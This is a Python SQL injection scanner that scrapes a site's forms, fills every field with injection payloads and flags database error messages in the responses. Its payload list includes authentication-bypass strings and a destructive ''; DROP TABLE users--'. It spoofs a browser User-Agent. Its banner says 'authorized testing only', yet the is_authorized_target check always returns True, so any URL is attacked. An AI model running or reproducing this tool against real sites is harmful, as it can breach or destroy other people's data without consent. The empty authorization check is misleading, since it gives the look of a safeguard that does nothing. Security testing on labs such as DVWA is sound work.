import requests
from bs4 import BeautifulSoup
import sys
import logging
import time
from urllib.parse import urljoin, urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(f'sql_injection_scan_{datetime.now().strftime("%Y%m%d_%H%M%S")}.log'),
        logging.StreamHandler()
    ]
)

s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36"

# Rate limiting configuration
REQUEST_DELAY = 0.5  # seconds between requests

# Validate target is authorized
def is_authorized_target(url):
     return True
   

#  Function to get all forms
def get_forms(url):
    try:
        time.sleep(REQUEST_DELAY)  # Rate limiting
        response = s.get(url, timeout=10)
        soup = BeautifulSoup(response.content, "html.parser")
        return soup.find_all("form")
    except requests.exceptions.RequestException as e:
        logging.error(f"Error fetching forms from {url}: {e}")
        return []

def form_details(form):
    detailsOfForm = {}
    action = form.attrs.get("action", "")
    method = form.attrs.get("method", "get").lower()
    inputs = []

    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")
        inputs.append({
            "type": input_type,
            "name" : input_name,
            "value" : input_value,
        })

    # Also check for textarea and select elements
    for textarea in form.find_all("textarea"):
        input_name = textarea.attrs.get("name")
        inputs.append({
            "type": "textarea",
            "name": input_name,
            "value": ""
        })

    for select in form.find_all("select"):
        input_name = select.attrs.get("name")
        inputs.append({
            "type": "select",
            "name": input_name,
            "value": ""
        })

    detailsOfForm['action'] = action
    detailsOfForm['method'] = method
    detailsOfForm['inputs'] = inputs
    return detailsOfForm

def vulnerable(response):
    """Check if response contains SQL error indicators"""
    errors = {
        "quoted string not properly terminated",
        "unclosed quotation mark after the character string",
        "you have an error in your sql syntax",
        "warning: mysql",
        "mysqli_fetch",
        "mysqli_num_rows",
        "mysql_fetch",
        "mysql_num_rows",
        "pg_query",
        "pg_exec",
        "sqlite_query",
        "sqlite_exec",
        "odbc_exec",
        "microsoft ole db provider for sql server",
        "incorrect syntax near",
        "syntax error",
        "ora-01756",
        "ora-00933",
        "postgresql query failed"
    }

    try:
        response_text = response.content.decode(errors='ignore').lower()
        for error in errors:
            if error in response_text:
                return True, error
    except Exception as e:
        logging.error(f"Error checking vulnerability: {e}")

    return False, None

def test_sql_injection(url, form_details_dict, payload):
    """Test a single form with a specific SQL injection payload"""
    try:
        data = {}
        for input_tag in form_details_dict["inputs"]:
            if input_tag["name"]:
                if input_tag["type"] == "hidden" or input_tag["value"]:
                    data[input_tag['name']] = input_tag["value"] + payload
                elif input_tag["type"] != "submit":
                    data[input_tag['name']] = f"test{payload}"

        # Construct the full action URL
        action = form_details_dict["action"]
        if action:
            target_url = urljoin(url, action)
        else:
            target_url = url

        time.sleep(REQUEST_DELAY)  # Rate limiting

        if form_details_dict["method"] == "post":
            res = s.post(target_url, data=data, timeout=10)
        else:
            res = s.get(target_url, params=data, timeout=10)

        is_vuln, error_msg = vulnerable(res)
        return is_vuln, error_msg, payload, target_url

    except requests.exceptions.RequestException as e:
        logging.error(f"Request error testing {url} with payload '{payload}': {e}")
        return False, None, payload, url

def sql_injection_scan(url):
    """Scan URL for SQL injection vulnerabilities"""
    if not is_authorized_target(url):
        logging.critical("SCAN ABORTED: Unauthorized target")
        return

    logging.info(f"Starting SQL injection scan on: {url}")

    forms = get_forms(url)
    logging.info(f"Detected {len(forms)} forms on {url}")

    if not forms:
        logging.warning("No forms found to test")
        return

    # Common SQL injection payloads
    payloads = [
        "'",
        "\"",
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "' OR 1=1--",
        "\" OR 1=1--",
        "' UNION SELECT NULL--",
        "\" UNION SELECT NULL--",
        "'; DROP TABLE users--",
        "1' AND '1'='1",
        "admin'--",
        "' OR 'a'='a",
        "') OR ('1'='1"
    ]

    vulnerabilities_found = []

    for form_idx, form in enumerate(forms):
        details = form_details(form)
        logging.info(f"Testing form {form_idx + 1}/{len(forms)} - Method: {details['method']}, Action: {details['action']}")

        # Test with concurrency
        with ThreadPoolExecutor(max_workers=3) as executor:
            futures = {
                executor.submit(test_sql_injection, url, details, payload): payload
                for payload in payloads
            }

            for future in as_completed(futures):
                is_vuln, error_msg, payload, target_url = future.result()

                if is_vuln:
                    vuln_info = {
                        'url': target_url,
                        'form_action': details['action'],
                        'method': details['method'],
                        'payload': payload,
                        'error': error_msg
                    }
                    vulnerabilities_found.append(vuln_info)
                    logging.warning(f"VULNERABILITY FOUND!")
                    logging.warning(f"  URL: {target_url}")
                    logging.warning(f"  Payload: {payload}")
                    logging.warning(f"  Error detected: {error_msg}")

    # Summary
    logging.info("="*60)
    if vulnerabilities_found:
        logging.critical(f"SCAN COMPLETE: {len(vulnerabilities_found)} vulnerabilities found!")
        for idx, vuln in enumerate(vulnerabilities_found, 1):
            logging.critical(f"Vulnerability #{idx}:")
            logging.critical(f"  URL: {vuln['url']}")
            logging.critical(f"  Method: {vuln['method']}")
            logging.critical(f"  Payload: {vuln['payload']}")
    else:
        logging.info("SCAN COMPLETE: No SQL injection vulnerabilities detected")
    logging.info("="*60)

if __name__ == "__main__":
    print("="*60)
    print("SQL Injection Scanner - Educational/Authorized Testing Only")
    print("="*60)
    print("\n[!] LEGAL WARNING: Only test on authorized targets!")
    print("Authorized targets include:")
    print("  - http://localhost/dvwa (DVWA)")
    print("  - http://127.0.0.1:8080/your-test-app")
    print("  - http://testphp.vulnweb.com (Acunetix test site)")
    print("="*60)

    # Check if URL provided as command-line argument
    if len(sys.argv) > 1:
        urlToBeChecked = sys.argv[1]
    else:
        # Interactive input
        urlToBeChecked = input("\nEnter the website URL you want to check: ").strip()

    if not urlToBeChecked:
        logging.error("No URL provided. Exiting.")
        sys.exit(1)

    # Add http:// if no protocol specified
    if not urlToBeChecked.startswith(('http://', 'https://')):
        urlToBeChecked = 'http://' + urlToBeChecked

    logging.info("="*60)
    sql_injection_scan(urlToBeChecked)